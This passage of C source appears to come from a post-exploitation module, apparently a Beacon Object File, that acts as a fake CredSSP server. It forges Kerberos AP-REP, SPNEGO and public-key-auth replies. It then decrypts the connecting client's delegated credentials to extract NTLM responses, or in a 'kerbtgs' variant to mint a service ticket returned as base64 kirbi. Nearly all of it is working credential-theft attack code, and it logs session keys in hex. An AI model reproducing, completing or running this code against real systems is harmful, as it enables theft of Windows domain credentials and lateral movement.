    //keep the per-run seqNum from DgbServerInit (initSeq was %u)
    DGB_DBG("[DGB] round 2: using seqNum=0x%08X (initSeq was %u)",
        (unsigned)ctx->seqNum, initSeq);

    DgbCredsspSetContext(ctx->acceptorEtype, ctx->acceptorSubkey, ctx->acceptorSubkeyLen);

    //10 build EncAPRepPart
    DGB_DBG("[DGB] round 2: acceptorSubkey etype=%d len=%u",
        ctx->acceptorEtype, ctx->acceptorSubkeyLen);
    DgbLogHex("acceptor-subkey", ctx->acceptorSubkey, ctx->acceptorSubkeyLen, 16);

    KERB_ENCRYPTED_AP_REPLY encApRep;
    MSVCRT$memset(&encApRep, 0, sizeof(encApRep));
    encApRep.bit_mask = KERB_ENCRYPTED_AP_REPLY_subkey_present | KERB_ENCRYPTED_AP_REPLY_sequence_number_present;
    MSVCRT$memcpy(&encApRep.client_time, &ctime, sizeof(KERB_TIME));
    encApRep.client_usec = cusec;
    encApRep.subkey.keytype = ctx->acceptorEtype;
    encApRep.subkey.keyvalue.length = ctx->acceptorSubkeyLen;
    encApRep.subkey.keyvalue.value = ctx->acceptorSubkey;
    encApRep.sequence_number = (uint32_t)ctx->seqNum;

    DGB_BUFFER encApRepDer = {0};
    if (!DgbKrbEncodeEncryptedApReply(&encApRep, &encApRepDer)) {
        DGB_ERR( "[DGB] round 2: could not encode EncAPRepPart");
        return FALSE;
    }
    DGB_DBG("[DGB] round 2: EncAPRepPart len=%d", encApRepDer.length);
    DgbLogBuf("enc-aprep-part", &encApRepDer, 32);

    //11 encrypt EncAPRepPart
    DGB_DBG("[DGB] round 2: encrypting AP-REP with tktKey etype=%d ku=%d keyLen=%d plainLen=%d",
        tktKeyEtype, KU_ApRepEncryptedPart, tktKeyLen, encApRepDer.length);
    DgbLogHex("r2-ticket-key", tktKey, tktKeyLen, 16);

    DGB_BUFFER encKeyBuf = {0};
    DgbBufInit(&encKeyBuf, tktKeyLen);
    DgbBufAppend(&encKeyBuf, tktKey, tktKeyLen);

    DGB_BUFFER encApRepCipher = {0};
    if (!DgbKrbEncrypt(tktKeyEtype, KU_ApRepEncryptedPart, &encKeyBuf, &encApRepDer, &encApRepCipher)) {
        DGB_ERR( "[DGB] round 2: could not encrypt EncAPRepPart");
        DgbBufFree(&encApRepDer);
        DgbBufFree(&encKeyBuf);
        return FALSE;
    }
    DgbBufFree(&encApRepDer);
    DgbBufFree(&encKeyBuf);

    DGB_DBG("[DGB] round 2: AP-REP enc-part cipher len=%u", encApRepCipher.length);
    DgbLogBuf("r2-cipher", &encApRepCipher, 16);

    //12 build AP-REP
    KERB_AP_REPLY apRep;
    MSVCRT$memset(&apRep, 0, sizeof(apRep));
    apRep.version = 5;
    apRep.message_type = 15;
    apRep.encrypted_part.encryption_type = tktKeyEtype;
    apRep.encrypted_part.cipher_text.length = encApRepCipher.length;
    apRep.encrypted_part.cipher_text.value = encApRepCipher.data;

    DGB_BUFFER apRepDer = {0};
    if (!DgbKrbEncodeApReply(&apRep, &apRepDer)) {
        DGB_ERR( "[DGB] round 2: could not encode AP-REP");
        DgbBufFree(&encApRepCipher);
        return FALSE;
    }
    DgbBufFree(&encApRepCipher);
    DGB_DBG("[DGB] round 2: AP-REP len=%d", apRepDer.length);

    //13 wrap in GSS
    DGB_BUFFER gssApRep = {0};
    if (!DgbServerWrapGssIct(&apRepDer, 0x0200, TRUE, &gssApRep)) {
        DGB_ERR( "[DGB] round 2: could not wrap AP-REP in GSS");
        DgbBufFree(&apRepDer);
        return FALSE;
    }
    DgbBufFree(&apRepDer);
    DGB_DBG("[DGB] round 2: GSS AP-REP len=%d", gssApRep.length);
    DgbLogBuf("gss-aprep", &gssApRep, 32);

    //14 compute MechListMIC
    DGB_DBG("[DGB] round 2: mechlistDer.len=%d acceptorKeyLen=%d seqNum=%llu",
        ctx->mechlistDer.length, ctx->acceptorSubkeyLen, (unsigned long long)ctx->seqNum);
    DgbLogBuf("mechlist", &ctx->mechlistDer, 16);
    DgbLogHex("acceptor-key", ctx->acceptorSubkey, ctx->acceptorSubkeyLen, 16);

    DGB_BUFFER mic = {0};
    if (ctx->mechlistDer.length > 0) {
        DGB_DBG("[DGB] round 2: calling DgbServerComputeMic");
        if (!DgbServerComputeMic(ctx, &ctx->mechlistDer, &mic)) {
            DGB_DBG("[DGB] round 2: MIC computation unsuccessful (proceeding without it)");
        } else {
            DGB_DBG("[DGB] round 2: MIC len=%d", mic.length);
            DgbLogBuf("MIC", &mic, 28);
        }
    } else {
        DGB_DBG("[DGB] round 2: no mechlist, skipping MIC");
    }

    //15 build SPNEGO NegTokenResp
    DGB_BUFFER negTokenResp = {0};
    if (!DgbServerBuildNegTokenResp(1, &gssApRep, mic.length > 0 ? &mic : NULL, FALSE, &negTokenResp)) {
        DGB_ERR( "[DGB] round 2: could not build NegTokenResp");
        DgbBufFree(&gssApRep);
        DgbBufFree(&mic);
        return FALSE;
    }
    DgbBufFree(&gssApRep);
    DgbBufFree(&mic);
    DGB_DBG("[DGB] round 2: NegTokenResp len=%d", negTokenResp.length);
    DgbLogBuf("neg-token-response", &negTokenResp, 32);

    //16w rap in TSRequest
    if (!DgbServerBuildTsRequestWithNego(&negTokenResp, output)) {
        DGB_ERR( "[DGB] round 2: could not build TSRequest");
        DgbBufFree(&negTokenResp);
        return FALSE;
    }
    DgbBufFree(&negTokenResp);
    DGB_DBG("[DGB] round 2: output len=%d", output->length);
    DgbLogBuf("TSRequest", output, 32);

    return TRUE;
}


//round 3 pubkeyauth

BOOL DgbServerRound3(
    DGB_SERVER_CTX* ctx,
    const DGB_BUFFER* input,
    const DGB_BUFFER* certPubKey,
    DGB_BUFFER* output)
{
    DGB_DBG("[DGB] round 3: begin");
    DGB_DBG("[DGB] round 3: ctx=%p input=%p certPubKey=%p output=%p",
        (void*)ctx, (void*)input, (void*)certPubKey, (void*)output);

    if (!input || !input->data) {
        DGB_ERR( "[DGB] round 3: input is NULL");
        return FALSE;
    }
    DGB_DBG("[DGB] round 3: input len=%u", input->length);

    if (!certPubKey || !certPubKey->data) {
        DGB_ERR( "[DGB] round 3: certPubKey is NULL");
        return FALSE;
    }
    DGB_DBG("[DGB] round 3: certPubKey len=%u", certPubKey->length);

    DgbBufClear(output);
    ctx->currentRound = 3;

    TSRequest* ts = NULL;
    if (!DgbTsDecodeRequest(input->data, input->length, &ts) || !ts) {
        DGB_ERR( "[DGB] round 3: TSRequest decode unsuccessful");
        return FALSE;
    }
    DGB_DBG("[DGB] round 3: TSRequest decoded ok");

    DGB_BUFFER clientNonce = {0};
    if (ts->ClientNonce.value && ts->ClientNonce.length > 0) {
        DGB_DBG("[DGB] round 3: ClientNonce len=%u", ts->ClientNonce.length);
        DgbBufInit(&clientNonce, ts->ClientNonce.length);
        DgbBufAppend(&clientNonce, ts->ClientNonce.value, ts->ClientNonce.length);
        DgbLogBuf("r3-nonce", &clientNonce, 16);
    } else {
        DGB_DBG("[DGB] round 3: no ClientNonce in TSRequest");
    }

    DGB_DBG("[DGB] round 3: calling BindingHash clientNonce=%u certPubKey=%u",
        clientNonce.length, certPubKey->length);

    DGB_BUFFER bhServer = {0};
    if (!DgbCredsspBindingHash(
            clientNonce.data, clientNonce.length,
            certPubKey->data, certPubKey->length,
            FALSE, &bhServer)) {
        DGB_ERR( "[DGB] round 3: BindingHash unsuccessful");
        DgbBufFree(&clientNonce);
        DgbTsFreeRequest(ts);
        return FALSE;
    }
    DGB_DBG("[DGB] round 3: BindingHash ok, len=%u", bhServer.length);
    DgbLogBuf("r3-binding-hash", &bhServer, 32);

    //GSS wrap sequence starts one past the AP-REP/MIC sequence number
    DgbCredsspInitSeq(ctx->seqNum + 1);
    DGB_DBG("[DGB] round 3: encrypting reply, etype=%d keyLen=%u seqNum=0x%08X",
        ctx->acceptorEtype, ctx->acceptorSubkeyLen, (unsigned)(ctx->seqNum + 1));

    DGB_BUFFER pubKeyReply = {0};
    if (!DgbCredsspEncryptPubKeyAuthReply(
            ctx->acceptorEtype,
            ctx->acceptorSubkey, ctx->acceptorSubkeyLen,
            bhServer.data,
            &pubKeyReply)) {
        DGB_ERR( "[DGB] round 3: encrypt reply unsuccessful");
        DgbBufFree(&bhServer);
        DgbBufFree(&clientNonce);
        DgbTsFreeRequest(ts);
        return FALSE;
    }
    DGB_DBG("[DGB] round 3: encrypted reply len=%u", pubKeyReply.length);
    DgbLogBuf("r3-wrap", &pubKeyReply, 32);

    BOOL ok = DgbServerBuildTsRequestWithPubKey(&pubKeyReply, output);
    if (ok) {
        DGB_DBG("[DGB] round 3: TSRequest len=%u", output->length);
        DgbLogBuf("r3-tsrequest", output, 16);
    }

    DgbBufFree(&pubKeyReply);
    DgbBufFree(&bhServer);
    DgbBufFree(&clientNonce);
    DgbTsFreeRequest(ts);

    return ok;
}


//round 4: authinfo -> ntlm extraction

BOOL DgbServerRound4(
    DGB_SERVER_CTX* ctx,
    const DGB_BUFFER* input,
    BOOL ntlmv2,
    const wchar_t* userName,
    DGB_BUFFER* ntResponseOut)
{
    DGB_DBG("[DGB] round 4: begin, input len=%u", input ? input->length : 0);
    DgbBufClear(ntResponseOut);
    ctx->currentRound = 4;

    TSRequest* ts = NULL;
    if (!DgbTsDecodeRequest(input->data, input->length, &ts) || !ts) {
        DGB_ERR( "[DGB] round 4: DgbTsDecodeRequest unsuccessful");
        return FALSE;
    }
    DGB_DBG("[DGB] round 4: TSRequest decoded, Flags=0x%X", ts->Flags);

    if (!(ts->Flags & TSREQUEST_HAS_AUTHINFO) ||
        !ts->AuthInfo.value || ts->AuthInfo.length == 0) {
        DGB_ERR( "[DGB] round 4: no AuthInfo (Flags=0x%X len=%u)",
            ts->Flags, ts->AuthInfo.length);
        DgbTsFreeRequest(ts);
        return FALSE;
    }
    DGB_DBG("[DGB] round 4: AuthInfo len=%u", ts->AuthInfo.length);

    DGB_BUFFER authInfoPlain = {0};
    if (!DgbCredsspDecryptAuthInfo(
            ctx->acceptorEtype,
            ctx->acceptorSubkey, ctx->acceptorSubkeyLen,
            ts->AuthInfo.value, ts->AuthInfo.length,
            &authInfoPlain)) {
        DGB_ERR( "[DGB] round 4: DgbCredsspDecryptAuthInfo unsuccessful");
        DgbTsFreeRequest(ts);
        return FALSE;
    }
    DGB_DBG("[DGB] round 4: AuthInfo decrypted, plain len=%u", authInfoPlain.length);

    TSCredentials* creds = NULL;
    if (!DgbTsDecodeCredentials(authInfoPlain.data, authInfoPlain.length, &creds) || !creds) {
        DGB_ERR( "[DGB] round 4: DgbTsDecodeCredentials unsuccessful");
        DgbBufFree(&authInfoPlain);
        DgbTsFreeRequest(ts);
        return FALSE;
    }
    DGB_DBG("[DGB] round 4: TSCredentials decoded ok");

    BOOL ok = DgbNtlmExtractFromTSCredentials(creds, ctx->tssspCtxHigh, ntlmv2, userName, ntResponseOut);

    DgbTsFreeCredentials(creds);
    DgbBufFree(&authInfoPlain);
    DgbTsFreeRequest(ts);

    return ok;
}



//round 4 variant for kerbtgs mode: same preamble (decode TSRequest, decrypt
//AuthInfo, decode TSCredentials), then mint the service ticket via the
//CredIso Kerberos interface instead of the NTLM extraction

BOOL DgbServerRound4Kerb(
    DGB_SERVER_CTX* ctx,
    const DGB_BUFFER* input,
    const wchar_t* spn,
    const wchar_t* tgsDomain,
    const wchar_t* procDomain,
    const wchar_t* procUser,
    DGB_BUFFER* kirbiB64Out)
{
    DGB_DBG("[DGB] round 4k: begin, input len=%u spn=%ls", input ? input->length : 0, spn);
    DGB_DBG("[DGB] round 4k: LogonCred extraction under tsssp ctxHigh=0x%p",
        (void*)ctx->tssspCtxHigh);
    DgbBufClear(kirbiB64Out);
    ctx->currentRound = 4;

    TSRequest* ts = NULL;
    if (!DgbTsDecodeRequest(input->data, input->length, &ts) || !ts) {
        DGB_ERR( "[DGB] round 4k: DgbTsDecodeRequest unsuccessful");
        return FALSE;
    }

    if (!(ts->Flags & TSREQUEST_HAS_AUTHINFO) ||
        !ts->AuthInfo.value || ts->AuthInfo.length == 0) {
        DGB_ERR( "[DGB] round 4k: no AuthInfo (Flags=0x%X len=%u)",
            ts->Flags, ts->AuthInfo.length);
        DgbTsFreeRequest(ts);
        return FALSE;
    }

    DGB_BUFFER authInfoPlain = {0};
    if (!DgbCredsspDecryptAuthInfo(
            ctx->acceptorEtype,
            ctx->acceptorSubkey, ctx->acceptorSubkeyLen,
            ts->AuthInfo.value, ts->AuthInfo.length,
            &authInfoPlain)) {
        DGB_ERR( "[DGB] round 4k: DgbCredsspDecryptAuthInfo unsuccessful");
        DgbTsFreeRequest(ts);
        return FALSE;
    }

    TSCredentials* creds = NULL;
    if (!DgbTsDecodeCredentials(authInfoPlain.data, authInfoPlain.length, &creds) || !creds) {
        DGB_ERR( "[DGB] round 4k: DgbTsDecodeCredentials unsuccessful");
        DgbBufFree(&authInfoPlain);
        DgbTsFreeRequest(ts);
        return FALSE;
    }

    BOOL ok = DgbKerbtgsFromTSCreds(creds, ctx->tssspCtxHigh,
        spn, tgsDomain,
        ctx->realm, ctx->user, ctx->pass,
        procDomain, procUser,
        kirbiB64Out);

    DgbTsFreeCredentials(creds);
    DgbBufFree(&authInfoPlain);
    DgbTsFreeRequest(ts);

    return ok;
}
